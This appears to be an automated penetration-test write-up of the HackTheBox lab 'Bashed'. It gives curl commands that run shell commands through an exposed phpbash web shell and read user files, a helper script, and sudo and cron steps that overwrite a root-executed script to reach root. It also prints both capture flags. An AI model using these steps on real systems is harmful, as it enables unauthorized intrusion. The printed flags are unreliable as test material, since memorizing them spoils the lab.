# Bashed (HTB machine 118)

- **Difficulty** 30 (Easy), Linux
- **Started** 2026-11-26T07:13:57Z, IP `10.129.137.119`
- **ArTeX task** 11
- **User flag** `900ddb3e93deb8abb7746f9e02dcb4ca` — accepted
- **Root flag** `9c1568c9f0cde356e3646c60f38a7dca` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 124 blobs referencing `10.129.137.119`.
- ArTeX task `11`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — phpbash.php unauthenticated web shell (www-data RCE) (finding #20, `Unauthenticated RCE / web shell`)
  - **critical** — www-data -> scriptmanager -> root via writable /scripts/test.py executed by root cron (finding #21, `Privilege escalation (sudo + writable cron-executed script)`)

## Evidence-backed expansion

### Enumeration

- Host: 10.129.137.119 (bashed), asset 125; HTTP service on port 80, asset 127 (Apache/2.4.18 (Ubuntu), PHP, page title "Arrexel's Development Site"). (finding #20)
- Endpoint: POST http://10.129.137.119/dev/phpbash.php, body parameter cmd (asset 130). GET on the same path returns the shell page (HTTP 200). (finding #20)
- Affected principal: the Apache worker user www-data (uid 33) and everything that user can reach — web content, /home/arrexel, sudo rights, world-readable system files. (finding #20)
- Version note: classic phpbash.php (phpbash 0.5-style single-file shell). Root cause is the file's deployment, not a PHP/Apache CVE: Apache 2.4.18 itself was not exploited. (finding #20)
- Host: bashed / 10.129.137.119 (Linux, HTB Easy). (finding #21)
- Writable-to-root-executed object: /scripts/test.py (owner scriptmanager, mode -rw-r--r--), inside directory /scripts (drwxrwxr-- scriptmanager scriptmanager). (finding #21)
- Privilege boundary #1: sudoers line User www-data may run the following commands on bashed: (scriptmanager : scriptmanager) NOPASSWD: <redacted>. (finding #21)
- Privilege boundary #2: the root scheduled job that runs /scripts/test.py (evidenced by root-owned /scripts/test.txt being rewritten at boot-minute cadence). (finding #21)
- Entry point (separate finding): /dev/phpbash.php web shell (finding #20 / node 173). (finding #21)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #20 (critical, `Unauthenticated RCE / web shell`) — phpbash.php unauthenticated web shell (www-data RCE)**
- **Enumeration / affected scope:** (1) Host: 10.129.137.119 (bashed), asset 125; HTTP service on port 80, asset 127 (Apache/2.4.18 (Ubuntu), PHP, page title "Arrexel's Development Site"). (2) Endpoint: POST http://10.129.137.119/dev/phpbash.php, body parameter cmd (asset 130). GET on the same path returns the shell page (HTTP 200). (3) Affected principal: the Apache worker user www-data (uid 33) and everything that user can reach — web content, /home/arrexel, sudo rights, world-readable system files. (4) Version note: classic phpbash.php (phpbash 0.5-style single-file shell). Root cause is the file's deployment, not a PHP/Apache CVE: Apache 2.4.18 itself was not exploited.
- **Attack path:** http://10.129.137.119/dev/phpbash.php is a phpbash PHP web shell left deployed inside the Apache document root. A single unauthenticated POST to it with a body parameter cmd executes that string through the OS shell and returns raw stdout, giving any network client arbitrary command execution as www-data on the host bashed.
- **Key reproduction steps:** (1) Confirm the shell page is served without authentication: curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' \ http://10.129.137.119/dev/phpbash.php # 200 (2) Execute commands through the cmd body parameter (multiple commands in one request work): curl -s --noproxy '*' -X POST -d 'cmd=id;hostname;whoami' \ http://10.129.137.119/dev/phpbash.php (3) Read a sensitive file as the web user: curl -s --noproxy '*' -X POST --data-urlencode 'cmd=cat /home/arrexel/user.txt' \ http://10.129.137.119/dev/phpbash.php (4) (Optional) Wrap it in a helper to drive the shell interactively: cat > q.sh <<'EOF' #!/bin/bash curl -s --noproxy '*' -X POST --data-urlencode "cmd=$1" http://10.129.137.119/dev/phpbash.php chmod +x q.sh ./q.sh 'id; sudo -l; ls -la /home' Parameter confirmation / counter-test: sending command=id instead of cmd=id returns the phpbash HTML page (no execution) — the working parameter is cmd.
- **Outcome / measured impact:** 10 of 10 distinct command payloads sent in the cmd body parameter returned command output as www-data (executed live, 2026-11-26). 1 of 1 attempted sensitive-file read succeeded: cat /home/arrexel/user.txt returned <hex omitted>. Identity confirmed on the first request: id -> uid=33(www-data) gid=33(www-data) groups=33(www-data), hostname -> bashed, whoami -> www-data. Defense encountered: none. No authentication, cookie, CSRF token or referer check was needed; a fresh client with no prior session got HTTP 200 on GET /dev/phpbash.php and successful execution on POST. Basis: executed live against the target (evidence captured in the work trace's command outputs; no HTTP traffic was auto-bound — see Evidence).

**Finding #21 (critical, `Privilege escalation (sudo + writable cron-executed script)`) — www-data -> scriptmanager -> root via writable /scripts/test.py executed by root cron**
- **Enumeration / affected scope:** (1) Host: bashed / 10.129.137.119 (Linux, HTB Easy). (2) Writable-to-root-executed object: /scripts/test.py (owner scriptmanager, mode -rw-r--r--), inside directory /scripts (drwxrwxr-- scriptmanager scriptmanager). (3) Privilege boundary #1: sudoers line User www-data may run the following commands on bashed: (scriptmanager : scriptmanager) NOPASSWD: <redacted>. (4) Privilege boundary #2: the root scheduled job that runs /scripts/test.py (evidenced by root-owned /scripts/test.txt being rewritten at boot-minute cadence). (5) Entry point (separate finding): /dev/phpbash.php web shell (finding #20 / node 173).
- **Attack path:** On HTB "bashed" (10.129.137.119), the web shell user www-data can sudo to scriptmanager without a password, scriptmanager owns the /scripts directory and the test.py inside it, and a root-owned scheduled job re-executes /scripts/test.py every minute. Overwriting that script therefore yields arbitrary code execution as root.
- **Key reproduction steps:** (1) Obtain a command channel as www-data through the phpbash web shell (see finding #20): curl -s --noproxy '*' -X POST -d 'cmd=id;hostname;whoami' http://10.129.137.119/dev/phpbash.php → uid=33(www-data) gid=33(www-data) groups=33(www-data) / bashed / www-data. (2) Enumerate sudo rights: sudo -l → (scriptmanager : scriptmanager) NOPASSWD: <redacted>. (3) Inspect the target as scriptmanager: sudo -u scriptmanager bash -c 'ls -la /scripts; cat /scripts/test.py; stat /scripts/test.txt' → /scripts is drwxrwxr-- scriptmanager scriptmanager; test.py is -rw-r--r-- scriptmanager scriptmanager (writable by the account we can become); test.txt is root root and its mtime tracks the boot minute. (4) Back up the original script (optional but shown in evidence), then overwrite /scripts/test.py as scriptmanager with a payload that stages a root-readable copy. (5) Wait up to ~60 s for the root job, then read the staged output: ls -la /tmp/r.txt; cat /tmp/r.txt → -rw-r--r-- 1 root root 72 and the root flag plus uid=0(root).
- **Outcome / measured impact:** Root code execution confirmed by id output: uid=0(root) gid=0(root) groups=0(root). One payload written (/scripts/test.py, 100 bytes), executed by the root job ~70 s after the write (write at 07:15:43 UTC; successful read at 07:16:53 UTC on the box) — 1 of 1 payload attempts executed. Sensitive data extracted: 1 of 1 target file read — /root/root.txt = <hex omitted>, copied to world-readable /tmp/r.txt (mode 644, owner root:root). Defense encountered: test.txt is root-owned and /scripts is normally unreadable to www-data (Permission denied on direct ls), which is exactly why the sudo -u scriptmanager pivot is required; the pivot succeeded on first try. Proof basis: executed live against the running target.

### Privilege escalation

- **Finding #20 (critical) — phpbash.php unauthenticated web shell (www-data RCE):** http://10.129.137.119/dev/phpbash.php is a phpbash PHP web shell left deployed inside the Apache document root. A single unauthenticated POST to it with a body parameter cmd executes that string through the OS shell and returns raw stdout, giving any network client arbitrary command execution as www-data on the host bashed.
- **Finding #21 (critical) — www-data -> scriptmanager -> root via writable /scripts/test.py executed by root cron:** On HTB "bashed" (10.129.137.119), the web shell user www-data can sudo to scriptmanager without a password, scriptmanager owns the /scripts directory and the test.py inside it, and a root-owned scheduled job re-executes /scripts/test.py every minute. Overwriting that script therefore yields arbitrary code execution as root.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 118).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=11` has status `done`, completed `2026-11-26T07:18:14.51115+00:00`.
- Findings recorded for this task: 2 (finding IDs #20, #21).

### Source references

- Queue entry: `notes/queue.json` (id 118, slug `bashed-118`, state `solved`, retired `true`).
- Task record: `data/tasks/11/` (3 files; task name `HTB Bashed (10.129.137.119)`).
- Local ARTEX task DB findings: #20, #21.
- Captured transcripts: `data/transcripts/conv-21.jsonl`, `data/transcripts/conv-22.jsonl`, `data/transcripts/exp11-planner.jsonl`, `data/transcripts/exp11-worker-i169.jsonl`, `data/transcripts/exp11-worker-i175.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 124 blobs referencing `10.129.137.119`.
- Historical ARTEX run log: `.work/logs/box-118.log` (main checkout).
